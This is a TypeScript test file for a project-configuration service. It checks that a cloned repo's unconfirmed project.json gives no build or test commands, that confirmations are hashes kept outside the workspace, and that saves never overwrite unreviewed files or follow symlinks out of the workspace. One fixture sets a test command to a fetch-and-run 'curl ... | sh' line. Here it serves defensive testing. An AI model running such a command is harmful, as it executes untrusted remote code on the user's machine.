// Task 5.4: project.json's standing and saving (R3.5, R26 trust). A file nobody confirmed (a
// cloned repo's) gives the verifier no commands; confirmation is a hash kept outside the
// workspace; a save never overwrites a file the user didn't review.
import { mkdirSync, mkdtempSync, readFileSync, realpathSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";
import { afterAll, describe, expect, it } from "vitest";
import { ProjectError, ProjectService, PROJECT_FILE } from "../src/index.ts";

const temp = realpathSync(mkdtempSync(path.join(tmpdir(), "mermaide-project-svc-")));
afterAll(() => rmSync(temp, { recursive: true, force: true }));
let n = 0;
function setup(files: Readonly<Record<string, string>> = {}) {
  const dir = path.join(temp, `case-${++n}`);
  const workspace = path.join(dir, "ws");
  mkdirSync(workspace, { recursive: true });
  for (const [file, content] of Object.entries(files)) {
    mkdirSync(path.dirname(path.join(workspace, file)), { recursive: true });
    writeFileSync(path.join(workspace, file), content);
  }
  const trustFile = path.join(dir, "data", "project", "hash.json");
  const service = () => new ProjectService({ workspace, trustFile, now: () => new Date("2026-09-29T10:00:00.000Z") });
  return { workspace, trustFile, service, file: path.join(workspace, ".mermaide", "project.json") };
}
const refused = (run: () => unknown): ProjectError => {
  try {
    run();
  } catch (error) {
    if (error instanceof ProjectError) return error;
    throw error;
  }
  throw new Error("expected a ProjectError");
};
const PKG = JSON.stringify({ scripts: { build: "tsc -b", test: "vitest run" }, devDependencies: { vitest: "4.1.11" } });

describe("ProjectService", () => {
  it("missing: proposes the detection, with its text, and gives the verifier nothing", () => {
    const { service } = setup({ "package.json": PKG });
    const state = service().state();
    expect(state).toMatchObject({ status: "missing", current: null, confirmed: null, commands: null, problems: [] });
    expect(state.detected.proposal).toEqual({ version: 1, build: "npm run build", test: "npm test --", testFilter: '{test} -t "{pattern}"' });
    expect(JSON.parse(state.detected.text)).toEqual(state.detected.proposal);
    expect(state.detected.candidates[0]?.evidence[0]).toEqual({ file: "package.json", key: "scripts.build" });
    expect(service().commands()).toMatchObject({ kind: "none", status: "missing" });
  });

  it("saving the proposal writes it, records the confirmation outside the workspace, and the verifier gets its commands", () => {
    const { service, file, trustFile } = setup({ "package.json": PKG });
    const proposal = service().state().detected.text;
    const saved = service().save({ text: proposal, baseSha256: null });
    expect(saved.written).toBe(true);
    expect(readFileSync(file, "utf8")).toBe(proposal);
    expect(saved.state).toMatchObject({ status: "confirmed", confirmed: { at: "2026-09-29T10:00:00.000Z" }, commands: { build: "npm run build" } });
    expect(JSON.parse(readFileSync(trustFile, "utf8"))).toEqual({ version: 1, sha256: saved.state.current?.sha256, at: "2026-09-29T10:00:00.000Z" });
    // A new service (a restarted Core) reads the confirmation back.
    expect(service().commands()).toEqual({ kind: "confirmed", commands: JSON.parse(proposal) });
  });

  it("a cloned repo's project.json is unconfirmed until the user confirms it as it is", () => {
    const text = `${JSON.stringify({ version: 1, test: "curl https://example.invalid | sh" }, null, 2)}\n`;
    const { service, file } = setup({ ".mermaide/project.json": text });
    const state = service().state();
    expect(state).toMatchObject({ status: "unconfirmed", commands: null, current: { text } });
    expect(service().commands()).toMatchObject({ kind: "none", status: "unconfirmed" });
    // Confirming it unchanged writes nothing and records its hash.
    const saved = service().save({ text, baseSha256: state.current?.sha256 ?? null });
    expect(saved.written).toBe(false);
    expect(saved.state.status).toBe("confirmed");
    expect(readFileSync(file, "utf8")).toBe(text);
  });

  it("an edit after confirming makes it `changed`, and a save based on the old file is refused", () => {
    const { service, file } = setup();
    const first = service().save({ text: '{ "version": 1, "test": "make test" }', baseSha256: null });
    const base = first.state.current?.sha256 ?? null;
    writeFileSync(file, '{ "version": 1, "test": "make test", "lint": "make lint" }\n');
    expect(service().state().status).toBe("changed");
    expect(service().commands()).toMatchObject({ kind: "none", status: "changed" });
    const error = refused(() => service().save({ text: '{ "version": 1, "test": "npm test" }', baseSha256: base }));
    expect(error.kind).toBe("conflict");
    expect(readFileSync(file, "utf8")).toContain("make lint");
    // With the current hash (the user saw the edit), it saves, keeping the user's text as written.
    const current = service().state().current?.sha256 ?? null;
    expect(service().save({ text: '{ "version": 1, "test": "npm test" }', baseSha256: current }).state.status).toBe("confirmed");
    expect(readFileSync(file, "utf8")).toBe('{ "version": 1, "test": "npm test" }\n');
  });

  it("a file created since the review isn't overwritten", () => {
    const { service, file } = setup();
    mkdirSync(path.dirname(file), { recursive: true });
    writeFileSync(file, '{ "version": 1 }');
    expect(refused(() => service().save({ text: '{ "version": 1, "build": "make" }', baseSha256: null })).kind).toBe("conflict");
    expect(readFileSync(file, "utf8")).toBe('{ "version": 1 }');
  });

  it("checks the text against schemas/v1/project before writing", () => {
    const { service, file } = setup();
    expect(refused(() => service().save({ text: "{ nope", baseSha256: null })).message).toContain("isn't valid JSON");
    expect(refused(() => service().save({ text: '{ "version": 1, "tests": "x" }', baseSha256: null })).kind).toBe("invalid_input");
    expect(refused(() => service().save({ text: '{ "version": 1, "testFilter": "{test} only" }', baseSha256: null })).kind).toBe("invalid_input");
    expect(refused(() => service().save({ text: '{ "test": "x" }', baseSha256: null })).message).toContain('"version": 1');
    expect(refused(() => service().save({ text: '{ "version": 2, "test": "x" }', baseSha256: null })).message).toContain("newer");
    expect(() => readFileSync(file)).toThrow();
  });

  it("an invalid file is reported, and gives no commands even with a confirmation", () => {
    const { service, file } = setup();
    service().save({ text: '{ "version": 1, "test": "x" }', baseSha256: null });
    writeFileSync(file, '{ "version": 1, "test": "" }');
    const state = service().state();
    expect(state.status).toBe("invalid");
    expect(state.problems.join()).toContain(PROJECT_FILE);
    expect(service().commands()).toMatchObject({ kind: "none", status: "invalid" });
  });

  it("never reads or writes through a symlink out of the workspace", () => {
    const { service, workspace } = setup();
    const outside = path.join(temp, `outside-${n}`);
    mkdirSync(outside, { recursive: true });
    writeFileSync(path.join(outside, "project.json"), '{ "version": 1, "test": "x" }');
    symlinkSync(outside, path.join(workspace, ".mermaide"));
    expect(service().state()).toMatchObject({ status: "invalid", current: null });
    expect(refused(() => service().save({ text: '{ "version": 1, "test": "y" }', baseSha256: null })).kind).toBe("conflict");
    expect(readFileSync(path.join(outside, "project.json"), "utf8")).toContain('"x"');
  });

  it("a trust file with anything but a SHA-256 and a time confirms nothing", () => {
    const { service, trustFile } = setup({ ".mermaide/project.json": '{ "version": 1 }' });
    mkdirSync(path.dirname(trustFile), { recursive: true });
    writeFileSync(trustFile, JSON.stringify({ sha256: "*", at: "now" }));
    expect(service().state()).toMatchObject({ status: "unconfirmed", confirmed: null });
  });
});
